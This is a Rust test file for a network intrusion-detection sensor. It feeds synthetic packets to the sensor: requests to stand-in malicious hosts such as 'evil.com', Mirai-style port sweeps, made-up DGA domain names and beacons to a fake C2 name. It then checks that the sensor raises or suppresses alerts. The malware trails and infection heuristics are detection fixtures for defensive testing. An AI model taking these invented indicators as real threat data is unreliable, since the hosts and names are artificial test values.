fn a_whitelisted_server_does_not_hide_a_listed_url() {
    let path = std::env::temp_dir().join(format!("mt-wl-url-{}", std::process::id()));
    std::fs::write(&path, "17.0.0.0/8\n").expect("write user whitelist");
    let hits = |src: &str, dst: &str, host: &str| {
        let extra = vec![format!("USER_WHITELIST {}", path.display())];
        let list = [
            ("good.com/bad.exe", MALWARE.0, "(static)"),
            ("17.253.144.10/bad.exe", MALWARE.0, "(static)"),
            ("17.253.144.10", MALWARE.0, "(static)"),
        ];
        let mut h = Harness::with_options(&list, HarnessOptions { extra, ..HarnessOptions::quiet() });
        let request = http_get("/bad.exe", Some(host), "Mozilla/5.0");
        h.feed_ip(&ipv4(6, src, dst, &tcp(40000, 80, 0x18, &request)), 1);
        h.trails()
    };
    assert_eq!(hits("10.0.0.5", "93.184.216.34", "good.com"), ["good.com/bad.exe"]);
    assert_eq!(hits("10.0.0.5", "17.253.144.10", "good.com"), ["good.com/bad.exe"]);
    assert!(hits("10.0.0.5", "17.253.144.10", "17.253.144.10").is_empty(), "the address itself is whitelisted");
    assert!(hits("17.1.2.3", "93.184.216.34", "good.com").is_empty(), "so is this client");
    let _ = std::fs::remove_file(&path);
}

/// A request in small segments, each padded to 60 bytes by the network card: the padding is not data.
#[test]
fn ethernet_padding_is_not_a_part_of_a_split_request() {
    for padded in [false, true] {
        let mut h = Harness::new(&[("evil.com", "x (malware)", "(static)")]);
        let mut seq = 1000;
        for part in ["GET / HTTP/1.1", "\r\n", "Host: ", "ev", "il.com", "\r\n", "\r\n"] {
            let mut frame = eth(
                &ipv4(6, "10.0.0.5", "198.51.100.7", &tcp_seq(40000, 80, 0x18, seq, part.as_bytes())),
                0x0800,
                None,
            );
            seq += part.len() as u32;
            if padded && frame.len() < 60 {
                frame.resize(60, 0);
            }
            h.feed(&frame, 1_700_000_000, 0, 14);
        }
        assert_eq!(h.trails(), ["evil.com"], "padded: {padded}");
    }
}

/// With segmentation offload (Windows) the capture sees a packet of the machine itself before the card
/// wrote its lengths: 0 is "not known", not "no data".
#[test]
fn a_length_of_zero_is_not_an_empty_packet() {
    let hello = maltrail_sensor::protocols::tls::build_client_hello("evil.com", true);
    let segment = tcp(40000, 443, 0x18, &hello);
    for (mut packet, at) in
        [(ipv4(6, "10.0.0.5", "198.51.100.7", &segment), 2), (ipv6(6, "fd00::5", "2001:db8::7", &segment), 4)]
    {
        packet[at..at + 2].fill(0);
        let mut h = Harness::new(&[("evil.com", "x (malware)", "(static)")]);
        h.feed_ip(&packet, 1_700_000_000);
        assert_eq!(h.trails(), ["evil.com"]);
    }
}

/// Mirai and its copies: a hacked camera knocks at one port of everybody.
#[test]
fn a_device_that_sweeps_the_internet_for_one_port_is_infected() {
    let run = |port: u16, network: &str| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        for i in 0..40u16 {
            h.feed_ip(&ipv4(6, "192.168.0.77", &format!("{network}.{i}"), &tcp(53000 + i, port, 0x02, b"")), 1);
        }
        h.feed_ip(&ipv4(17, "192.168.0.77", "192.0.2.3", &udp(1, 2, b"flush")), 3);
        h.events().iter().filter(|e| e.info == "potential infection (suspicious)").count()
    };
    for port in [22, 23, 2323, 5555, 7547, 8080] {
        assert_eq!(run(port, "31.45.61"), 1, "port {port}");
        assert_eq!(run(port, "192.168.7"), 0, "port {port}: inside, that is the admin");
    }
    assert_eq!(run(443, "31.45.61"), 0, "a browser");
    assert_eq!(run(445, "192.168.7"), 1, "a Windows worm goes for the neighbours");
}

fn failed(client: &str, server: &str, name: &str) -> Vec<u8> {
    ipv4(17, server, client, &udp(53, 40000, &dns_query(name, 1, 1, 0x8183)))
}

const RANDOM_NAMES: [&str; 11] = [
    "xkqwzlvb.com",
    "pqmnmpdcnl.net",
    "jbhqkobykwk.net",
    "fwoffgpzltm.org",
    "jlqcqzwfgl.info",
    "ztrkpwqmx.biz",
    "qhvbnmzz.com",
    "wrtplkjh.net",
    "vbnmtrwq.com",
    "kkqjzxcv.com",
    "mnbvcxzl.com",
];

#[test]
fn a_device_that_makes_up_names_is_reported_and_its_dns_server_is_not() {
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for (i, name) in RANDOM_NAMES.iter().enumerate() {
        // the device asks the Pi-hole, the Pi-hole asks the internet
        h.feed_ip(&failed("192.168.0.77", "192.168.0.100", name), 100 + 7 * i as u64);
        h.feed_ip(&failed("192.168.0.100", "9.9.9.9", name), 100 + 7 * i as u64);
    }
    let dga: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("dga")).collect();
    assert_eq!(dga.len(), 1, "{dga:?}");
    assert_eq!((dga[0].src_ip.as_str(), dga[0].dst_ip.as_str()), ("192.168.0.77", "192.168.0.100"));
    assert_eq!(dga[0].trail, "kkqjzxcv.com (one of 10 names that do not exist)");
}

/// A site that numbers its hosts with public addresses is an own network too: its devices'
/// failed names count for the DGA and dead-name-beacon heuristics like a private one's do.
#[test]
fn a_public_ip_site_gets_dga_and_dead_name_beacons_too() {
    // One outbound connection from another host of the same /16 in each scan window makes
    // 203.0.113. the site's network; a destination per seed keeps the seeds out of beaconing.
    let learn = |h: &mut Harness, at: u64, n: u16| {
        h.feed_ip(&ipv4(6, "203.0.113.1", &format!("9.9.9.{}", 1 + n % 200), &tcp(50000 + n, 443, 0x02, b"")), at);
    };
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    learn(&mut h, 100, 0);
    for (i, name) in RANDOM_NAMES.iter().enumerate() {
        h.feed_ip(&failed("203.0.113.77", "192.168.0.100", name), 101 + i as u64);
    }
    let dga: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("dga")).collect();
    assert_eq!(dga.len(), 1, "{dga:?}");

    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    for i in 0..20u64 {
        let sec = 1000 + 600 * i;
        learn(&mut h, sec, i as u16);
        h.feed_ip(&failed("203.0.113.77", "192.168.0.100", "gate.example-c2.com"), sec + 1);
    }
    let beacons: Vec<_> = h.events().into_iter().filter(|e| e.info.contains("beaconing")).map(|e| e.trail).collect();
    assert_eq!(beacons, ["gate.example-c2.com (NXDOMAIN)"]);
}

#[test]
fn a_name_that_is_gone_and_asked_for_on_a_timer_is_a_beacon() {
    let run = |name: &str, every: &[u64]| {
        let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
        let mut sec = 1000;
        for i in 0..20 {
            h.feed_ip(&failed("192.168.0.77", "192.168.0.100", name), sec);
            sec += every[i % every.len()];
        }
        h.events().into_iter().filter(|e| e.info.contains("beaconing")).map(|e| e.trail).collect::<Vec<_>>()
    };
    assert_eq!(run("gate.example-c2.com", &[600]), ["gate.example-c2.com (NXDOMAIN)"]);
    assert!(run("gate.example-c2.com", &[600, 30, 4000, 90]).is_empty(), "a person");
    assert!(run("wpad.example.com", &[600]).is_empty());
    assert!(run("_dns.resolver.arpa", &[600]).is_empty());
}

#[test]
fn two_signs_of_one_device_are_one_loud_verdict() {
    let verdicts = |h: &mut Harness| {
        h.events().into_iter().filter(|e| e.info == "potential malware infection (suspicious)").collect::<Vec<_>>()
    };
    let beacon = |h: &mut Harness, src: &str, from: u64| {
        for i in 0..12u16 {
            let syn = ipv4(6, src, "203.0.113.9", &tcp(50000 + i, 443, 0x02, b""));
            h.feed_ip(&syn, from + 60 * i as u64);
        }
    };
    let sweep = |h: &mut Harness, src: &str, at: u64| {
        for i in 0..40u16 {
            h.feed_ip(&ipv4(6, src, &format!("31.45.61.{i}"), &tcp(53000 + i, 23, 0x02, b"")), at);
        }
        h.feed_ip(&ipv4(17, src, "192.0.2.3", &udp(1, 2, b"flush")), at + 2);
    };
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    beacon(&mut h, "192.168.0.77", 1000);
    sweep(&mut h, "192.168.0.78", 3000);
    assert!(verdicts(&mut h).is_empty(), "one sign each");
    sweep(&mut h, "192.168.0.77", 4000);
    let got = verdicts(&mut h);
    assert_eq!(got.len(), 1, "{got:?}");
    assert_eq!(got[0].trail, "192.168.0.77 (beacon to 203.0.113.9:443, port 23 on many hosts)");
    assert_eq!(got[0].trail_type, "IP");

    // names alone never do: a DNS server asks for everybody
    let mut h = Harness::with_options(&[("bad.example", "emotet (malware)", "(static)")], HarnessOptions::heuristics());
    h.feed_ip(&ipv4(17, "192.168.0.77", "9.9.9.9", &udp(40000, 53, &dns_query("bad.example", 1, 1, 0x0100))), 10);
    for (i, name) in RANDOM_NAMES.iter().enumerate() {
        h.feed_ip(&failed("192.168.0.77", "9.9.9.9", name), 100 + 7 * i as u64);
    }
    let has = |h: &mut Harness, info: &str| h.events().iter().any(|e| e.info.contains(info));
    assert!(has(&mut h, "emotet") && has(&mut h, "dga"));
    assert!(verdicts(&mut h).is_empty());
    sweep(&mut h, "192.168.0.77", 4000);
    let got = verdicts(&mut h);
    assert_eq!(got.len(), 1, "{got:?}");
    assert!(got[0].trail.contains("emotet: bad.example, random names such as "), "{}", got[0].trail);

    // nor is what the whitelist keeps out of the log
    let list = std::env::temp_dir().join(format!("mt-sign-whitelist-{}", std::process::id()));
    for (entry, count) in [("203.0.113.50", 0), ("203.0.113.51", 1)] {
        std::fs::write(&list, format!("{entry}\n")).unwrap();
        let mut options = HarnessOptions::heuristics();
        options.extra.push(format!("USER_WHITELIST {}", list.display()));
        let mut h = Harness::with_options(&[("203.0.113.50:8443", "emotet (malware)", "(static)")], options);
        h.feed_ip(&ipv4(6, "192.168.0.77", "203.0.113.50", &tcp(50000, 8443, 0x02, b"")), 10);
        sweep(&mut h, "192.168.0.77", 4000);
        assert_eq!(verdicts(&mut h).len(), count, "{entry} whitelisted");
    }
    let _ = std::fs::remove_file(&list);

    // attacks that come in are no sign of a device of ours
    let mut h = Harness::with_options(&[], HarnessOptions::heuristics());
    sweep(&mut h, "198.51.100.7", 10);
    beacon(&mut h, "198.51.100.7", 100);
    assert!(verdicts(&mut h).is_empty());
}

/// "3 devices are infected" says something else among 5 devices than among 2,000.
#[test]
fn devices_of_ours_are_counted_by_the_day() {
    let mut h = trails(&[]);
    let day = 20_000 * 86_400;
    let question = |src: &str| ipv4(17, src, "9.9.9.9", &udp(40000, 53, &dns_query("example.com", 1, 1, 0x0100)));
    assert_eq!(h.state.shared.seen.count(), 0);
    for host in 1..=250u32 {
        for net in 1..=8 {
            h.feed_ip(&ipv4(6, &format!("192.168.{net}.{host}"), "1.1.1.1", &tcp(50000, 443, 0x02, b"")), day);
            h.feed_ip(&question(&format!("192.168.{net}.{host}")), day + 1); // the same device
        }
        h.feed_ip(&ipv4(6, &format!("8.8.4.{host}"), "192.168.1.1", &tcp(50000, 443, 0x02, b"")), day);
        // a visitor
    }
    let count = h.state.shared.seen.count();
    assert!((1980..=2020).contains(&count), "{count}");
    h.feed_ip(&question("192.168.1.1"), day + 86_400); // a day that has just begun says little
    assert_eq!(h.state.shared.seen.count(), count);
    h.feed_ip(&question("192.168.1.2"), day + 2 * 86_400 + 5);
    assert_eq!(h.state.shared.seen.count(), 1);
}
